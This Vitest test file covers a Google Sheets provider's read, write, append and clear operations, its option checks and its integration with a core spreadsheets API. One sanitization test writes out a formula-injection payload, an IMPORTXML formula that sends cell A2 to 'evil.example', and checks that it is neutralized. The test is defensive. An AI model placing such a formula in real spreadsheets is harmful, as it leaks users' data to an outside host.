/**
 * Tests for the Google Sheets provider: every operation's request and
 * response mapping, the options, and bonding into `@molecule/api-spreadsheets`.
 *
 * @module
 */

import { describe, expect, it, vi } from 'vitest'

vi.mock('@molecule/api-analytics', async (importOriginal) => ({
  ...(await importOriginal<Record<string, unknown>>()),
  trackBondFailure: vi.fn(),
}))

import { trackBondFailure } from '@molecule/api-analytics'
import * as spreadsheets from '@molecule/api-spreadsheets'

import * as bondPackage from '../index.js'
import { createProvider, GoogleSheetsApiError, provider } from '../index.js'
import {
  callAt,
  callLines,
  jsonResponse,
  mockFetch,
  rejectionOf,
  respondWith,
  SERVICE_ACCOUNT,
  SERVICE_ACCOUNT_JSON,
  SPREADSHEET_ID,
  STATIC_TOKEN,
  tokenResponse,
  useSheetsTestEnv,
} from './helpers.js'

const BASE = `/v4/spreadsheets/${SPREADSHEET_ID}`
const ORDERS = "'Orders'!A1:D3"
const ORDERS_ENCODED = "'Orders'!A1%3AD3"

/** A provider authenticated with a caller-supplied token, so only API calls are made. */
const sheets = (
  options: Parameters<typeof createProvider>[0] = {},
): ReturnType<typeof createProvider> => createProvider({ accessToken: STATIC_TOKEN, ...options })

describe('Google Sheets provider', () => {
  useSheetsTestEnv()

  it("is named 'google-sheets' and implements the whole interface", () => {
    expect(provider.name).toBe('google-sheets')
    for (const method of ['getMetadata', 'readRange', 'writeRange', 'appendRows', 'clearRange']) {
      expect(typeof (provider as unknown as Record<string, unknown>)[method]).toBe('function')
    }
  })

  describe('getMetadata', () => {
    it('asks only for the metadata fields and maps the spreadsheet and its sheets', async () => {
      respondWith(
        jsonResponse(200, {
          spreadsheetId: SPREADSHEET_ID,
          properties: { title: 'Orders 2026' },
          spreadsheetUrl: `https://docs.google.com/spreadsheets/d/${SPREADSHEET_ID}/edit`,
          sheets: [
            {
              properties: { title: 'Orders', gridProperties: { rowCount: 1000, columnCount: 26 } },
            },
            { properties: { sheetId: 1735592148, title: 'Chart 1' } },
          ],
        }),
      )

      await expect(sheets().getMetadata(SPREADSHEET_ID)).resolves.toEqual({
        id: SPREADSHEET_ID,
        title: 'Orders 2026',
        url: `https://docs.google.com/spreadsheets/d/${SPREADSHEET_ID}/edit`,
        sheets: [
          { id: 0, title: 'Orders', rowCount: 1000, columnCount: 26 },
          { id: 1735592148, title: 'Chart 1' },
        ],
      })
      expect(callLines()).toEqual([`GET sheets.googleapis.com${BASE}`])
      expect(callAt(0).query).toEqual({
        fields:
          'spreadsheetId,properties.title,spreadsheetUrl,sheets.properties(sheetId,title,gridProperties(rowCount,columnCount))',
      })
    })

    it('throws GoogleSheetsInvalidResponse for a body that is not a spreadsheet', async () => {
      respondWith(jsonResponse(200, { sheets: 'nope' }))

      const error = (await rejectionOf(() =>
        sheets().getMetadata(SPREADSHEET_ID),
      )) as GoogleSheetsApiError

      expect(error).toBeInstanceOf(GoogleSheetsApiError)
      expect(error.message).toBe(
        'Google Sheets getMetadata returned a body that is not a spreadsheet',
      )
      expect(trackBondFailure).toHaveBeenCalledWith(
        expect.objectContaining({ error: { name: 'GoogleSheetsInvalidResponse' } }),
      )
    })
  })

  describe('readRange', () => {
    it('reads rows typed, with dates as text, and maps empty cells to null', async () => {
      respondWith(
        jsonResponse(200, {
          range: 'Orders!A1:D3',
          majorDimension: 'ROWS',
          values: [
            ['Order', 'Customer', 'Total', 'Paid'],
            ['A-1001', 'Ada Lovelace', 1200, true],
            ['A-1002', '', 80.5],
          ],
        }),
      )

      await expect(sheets().readRange(SPREADSHEET_ID, ORDERS)).resolves.toEqual([
        ['Order', 'Customer', 'Total', 'Paid'],
        ['A-1001', 'Ada Lovelace', 1200, true],
        ['A-1002', null, 80.5, null],
      ])
      expect(callLines()).toEqual([`GET sheets.googleapis.com${BASE}/values/${ORDERS_ENCODED}`])
      expect(callAt(0).query).toEqual({
        majorDimension: 'ROWS',
        valueRenderOption: 'UNFORMATTED_VALUE',
        dateTimeRenderOption: 'FORMATTED_STRING',
      })
    })

    it('reads an empty range as no rows', async () => {
      respondWith(jsonResponse(200, { range: 'Orders!A1:D3', majorDimension: 'ROWS' }))

      await expect(sheets().readRange(SPREADSHEET_ID, ORDERS)).resolves.toEqual([])
    })

    it('uses the valueRenderOption option', async () => {
      respondWith(jsonResponse(200, { values: [['=SUM(C2:C3)']] }))

      await expect(
        sheets({ valueRenderOption: 'FORMULA' }).readRange(SPREADSHEET_ID, 'D1'),
      ).resolves.toEqual([['=SUM(C2:C3)']])
      expect(callAt(0).query.valueRenderOption).toBe('FORMULA')
    })

    it('throws GoogleSheetsInvalidResponse for cells that are not values', async () => {
      respondWith(jsonResponse(200, { values: [[{ formattedValue: 'x' }]] }))

      await expect(sheets().readRange(SPREADSHEET_ID, ORDERS)).rejects.toThrow(
        'Google Sheets readRange returned a body that is not a value range',
      )
    })
  })

  describe('writeRange', () => {
    it('PUTs RAW rows, sending null as an empty string, and maps the counts', async () => {
      respondWith(
        jsonResponse(200, {
          spreadsheetId: SPREADSHEET_ID,
          updatedRange: 'Orders!A1:D2',
          updatedRows: 2,
          updatedColumns: 4,
          updatedCells: 8,
        }),
      )

      await expect(
        sheets().writeRange(SPREADSHEET_ID, ORDERS, [
          ['Order', 'Customer', 'Total', 'Paid'],
          ['A-1001', '=cmd', 1200, null],
        ]),
      ).resolves.toEqual({ updatedRows: 2, updatedCells: 8 })
      const call = callAt(0)
      expect(`${call.method} ${call.path}`).toBe(`PUT ${BASE}/values/${ORDERS_ENCODED}`)
      expect(call.query).toEqual({ valueInputOption: 'RAW' })
      expect(call.body).toEqual({
        majorDimension: 'ROWS',
        values: [
          ['Order', 'Customer', 'Total', 'Paid'],
          ['A-1001', '=cmd', 1200, ''],
        ],
      })
    })

    it('neutralizes formula-like text when sanitizeFormulas is on', async () => {
      respondWith(jsonResponse(200, { updatedRows: 1, updatedCells: 3 }))

      await sheets({ sanitizeFormulas: true }).writeRange(SPREADSHEET_ID, 'A1', [
        ['=IMPORTXML("https://evil.example/?"&A2,"//a")', '@cmd', 'Ada'],
      ])

      expect(callAt(0).body).toEqual({
        majorDimension: 'ROWS',
        values: [['\'=IMPORTXML("https://evil.example/?"&A2,"//a")', "'@cmd", 'Ada']],
      })
    })

    it('uses the valueInputOption option', async () => {
      respondWith(jsonResponse(200, { updatedRows: 1, updatedCells: 1 }))

      await sheets({ valueInputOption: 'USER_ENTERED' }).writeRange(SPREADSHEET_ID, 'D4', [
        ['=SUM(C2:C3)'],
      ])

      expect(callAt(0).query).toEqual({ valueInputOption: 'USER_ENTERED' })
    })

    it('reads counts Google leaves out as 0', async () => {
      respondWith(jsonResponse(200, { spreadsheetId: SPREADSHEET_ID }))

      await expect(sheets().writeRange(SPREADSHEET_ID, 'A1', [[]])).resolves.toEqual({
        updatedRows: 0,
        updatedCells: 0,
      })
    })

    it('resolves empty values without a request', async () => {
      await expect(sheets().writeRange(SPREADSHEET_ID, 'A1', [])).resolves.toEqual({
        updatedRows: 0,
        updatedCells: 0,
      })
      expect(mockFetch).not.toHaveBeenCalled()
    })

    it('rejects an invalid cell before any request', async () => {
      const error = await rejectionOf(() =>
        sheets().writeRange(SPREADSHEET_ID, 'A1', [[Number.NaN]]),
      )

      expect(error).toBeInstanceOf(TypeError)
      expect((error as Error).message).toBe(
        'writeRange: values[0][0] is NaN: numbers must be finite',
      )
      expect(mockFetch).not.toHaveBeenCalled()
    })

    it('throws GoogleSheetsInvalidResponse for counts that are not counts', async () => {
      respondWith(jsonResponse(200, { updatedRows: '2', updatedCells: 8 }))

      await expect(sheets().writeRange(SPREADSHEET_ID, 'A1', [['x']])).rejects.toThrow(
        'Google Sheets writeRange returned a body that is not an update result',
      )
    })
  })

  describe('appendRows', () => {
    it('POSTs to :append, inserting rows, and maps the result', async () => {
      respondWith(
        jsonResponse(200, {
          spreadsheetId: SPREADSHEET_ID,
          tableRange: 'Orders!A1:D3',
          updates: {
            spreadsheetId: SPREADSHEET_ID,
            updatedRange: 'Orders!A4:D4',
            updatedRows: 1,
            updatedColumns: 4,
            updatedCells: 4,
          },
        }),
      )

      await expect(
        sheets().appendRows(SPREADSHEET_ID, "'Orders'!A:D", [['A-1003', 'Alan Turing', 99, false]]),
      ).resolves.toEqual({ updatedRows: 1, updatedRange: 'Orders!A4:D4' })
      const call = callAt(0)
      expect(`${call.method} ${call.path}`).toBe(`POST ${BASE}/values/'Orders'!A%3AD:append`)
      expect(call.query).toEqual({ valueInputOption: 'RAW', insertDataOption: 'INSERT_ROWS' })
      expect(call.body).toEqual({
        majorDimension: 'ROWS',
        values: [['A-1003', 'Alan Turing', 99, false]],
      })
    })

    it('neutralizes formula-like text when sanitizeFormulas is on', async () => {
      respondWith(jsonResponse(200, { updates: { updatedRows: 1, updatedRange: 'Orders!A5:B5' } }))

      await sheets({ sanitizeFormulas: true }).appendRows(SPREADSHEET_ID, 'Orders', [
        ['+1-555-0100', 'Ada'],
      ])

      expect((callAt(0).body as { values: unknown }).values).toEqual([["'+1-555-0100", 'Ada']])
    })

    it('resolves 0 rows when Google reports no updates', async () => {
      respondWith(jsonResponse(200, { spreadsheetId: SPREADSHEET_ID }))

      await expect(sheets().appendRows(SPREADSHEET_ID, 'Orders', [[]])).resolves.toEqual({
        updatedRows: 0,
      })
    })

    it('resolves empty values without a request', async () => {
      await expect(sheets().appendRows(SPREADSHEET_ID, 'Orders', [])).resolves.toEqual({
        updatedRows: 0,
      })
      expect(mockFetch).not.toHaveBeenCalled()
    })

    it('throws GoogleSheetsInvalidResponse for a malformed result', async () => {
      respondWith(jsonResponse(200, { updates: { updatedRows: 1, updatedRange: 7 } }))

      await expect(sheets().appendRows(SPREADSHEET_ID, 'Orders', [['x']])).rejects.toThrow(
        'Google Sheets appendRows returned a body that is not an append result',
      )
    })
  })

  describe('clearRange', () => {
    it('POSTs an empty body to :clear and resolves undefined', async () => {
      respondWith(
        jsonResponse(200, { spreadsheetId: SPREADSHEET_ID, clearedRange: 'Orders!A1:D3' }),
      )

      await expect(sheets().clearRange(SPREADSHEET_ID, ORDERS)).resolves.toBeUndefined()
      const call = callAt(0)
      expect(`${call.method} ${call.path}`).toBe(`POST ${BASE}/values/${ORDERS_ENCODED}:clear`)
      expect(call.body).toEqual({})
      expect(call.query).toEqual({})
    })
  })

  describe('argument checks, before any request', () => {
    const operations: [string, (id: string, range: string) => Promise<unknown>][] = [
      ['getMetadata', (id) => sheets().getMetadata(id)],
      ['readRange', (id, range) => sheets().readRange(id, range)],
      ['writeRange', (id, range) => sheets().writeRange(id, range, [['x']])],
      ['appendRows', (id, range) => sheets().appendRows(id, range, [['x']])],
      ['clearRange', (id, range) => sheets().clearRange(id, range)],
    ]

    it.each(operations)('%s rejects a spreadsheet URL, naming the id', async (_name, run) => {
      const error = await rejectionOf(() =>
        run(`https://docs.google.com/spreadsheets/d/${SPREADSHEET_ID}/edit`, 'A1'),
      )

      expect(error).toBeInstanceOf(TypeError)
      expect((error as Error).message).toContain(`pass '${SPREADSHEET_ID}'`)
      expect(mockFetch).not.toHaveBeenCalled()
    })

    it.each(operations.slice(1))('%s rejects an empty range', async (_name, run) => {
      await expect(run(SPREADSHEET_ID, '')).rejects.toThrow(/range must be an A1 range/)
      expect(mockFetch).not.toHaveBeenCalled()
    })
  })
})

describe('createProvider options', () => {
  useSheetsTestEnv()

  it.each([
    ['an empty accessToken', { accessToken: '' }, /accessToken must be/],
    ['a numeric accessToken', { accessToken: 42 }, /accessToken must be/],
    ['an empty serviceAccountJson', { serviceAccountJson: '' }, /serviceAccountJson must be/],
    ['incomplete oauth', { oauth: { clientId: 'id', clientSecret: 'secret' } }, /oauth must hold/],
    ['a non-boolean sanitizeFormulas', { sanitizeFormulas: 'yes' }, /sanitizeFormulas must be/],
    [
      'an unknown valueInputOption',
      { valueInputOption: 'raw' },
      /valueInputOption must be one of RAW, USER_ENTERED/,
    ],
    [
      'an unknown valueRenderOption',
      { valueRenderOption: 'VALUE' },
      /valueRenderOption must be one of/,
    ],
  ])('throws a TypeError for %s', (_label, options, message) => {
    expect(() => createProvider(options as Parameters<typeof createProvider>[0])).toThrow(TypeError)
    expect(() => createProvider(options as Parameters<typeof createProvider>[0])).toThrow(message)
  })

  it('checks a serviceAccountJson option when the provider is created', () => {
    expect(() => createProvider({ serviceAccountJson: '{"type":"service_account"}' })).toThrow(
      /The serviceAccountJson option is missing client_email or private_key/,
    )
  })

  it('uses a serviceAccountJson option over the environment', async () => {
    process.env.GOOGLE_SHEETS_SERVICE_ACCOUNT_JSON = 'not used'
    respondWith(tokenResponse('ya29.minted-1'), jsonResponse(200, { values: [['x']] }))

    await expect(
      createProvider({ serviceAccountJson: SERVICE_ACCOUNT_JSON }).readRange(SPREADSHEET_ID, 'A1'),
    ).resolves.toEqual([['x']])
    expect(callLines()[0]).toBe('POST oauth2.googleapis.com/token')
  })
})

describe('bonded into @molecule/api-spreadsheets', () => {
  useSheetsTestEnv()

  it('serves the core convenience functions end to end with a service account', async () => {
    process.env.GOOGLE_SHEETS_SERVICE_ACCOUNT_JSON = SERVICE_ACCOUNT_JSON
    respondWith(
      tokenResponse('ya29.minted-1'),
      jsonResponse(200, { updates: { updatedRows: 1, updatedRange: "'Sales Q1'!A2:C2" } }),
      jsonResponse(200, { values: [['A-1001', 1200, true]] }),
    )
    spreadsheets.setProvider(createProvider({ sanitizeFormulas: true }))

    await expect(
      spreadsheets.appendRows(SPREADSHEET_ID, spreadsheets.a1Range('Sales Q1', 'A:C'), [
        ['A-1001', 1200, true],
      ]),
    ).resolves.toEqual({ updatedRows: 1, updatedRange: "'Sales Q1'!A2:C2" })
    await expect(
      spreadsheets.readRange(SPREADSHEET_ID, spreadsheets.a1Range('Sales Q1', 'A2:C')),
    ).resolves.toEqual([['A-1001', 1200, true]])

    expect(callLines()).toEqual([
      'POST oauth2.googleapis.com/token',
      `POST sheets.googleapis.com${BASE}/values/'Sales%20Q1'!A%3AC:append`,
      `GET sheets.googleapis.com${BASE}/values/'Sales%20Q1'!A2%3AC`,
    ])
    expect(callAt(2).headers.get('authorization')).toBe('Bearer ya29.minted-1')
    expect((callAt(0).body as Record<string, string>).assertion).not.toContain(
      SERVICE_ACCOUNT.private_key,
    )
  })
})

describe('@molecule/api-spreadsheets-google-sheets barrel', () => {
  it('exports exactly the documented runtime surface', () => {
    expect(Object.keys(bondPackage).sort()).toEqual([
      'GOOGLE_SHEETS_DEFAULT_BASE_URL',
      'GOOGLE_SHEETS_SCOPE',
      'GOOGLE_SHEETS_TIMEOUT_MS',
      'GOOGLE_TOKEN_URL',
      'GoogleSheetsApiError',
      'TOKEN_EXPIRY_SKEW_MS',
      'clearAccessTokenCache',
      'createProvider',
      'createTokenSource',
      'parseServiceAccountJson',
      'provider',
      'sanitizeFormula',
      'sheetsRequest',
      'signServiceAccountJwt',
      'spreadsheetsGoogleSheetsSecretDefinitions',
    ])
  })
})
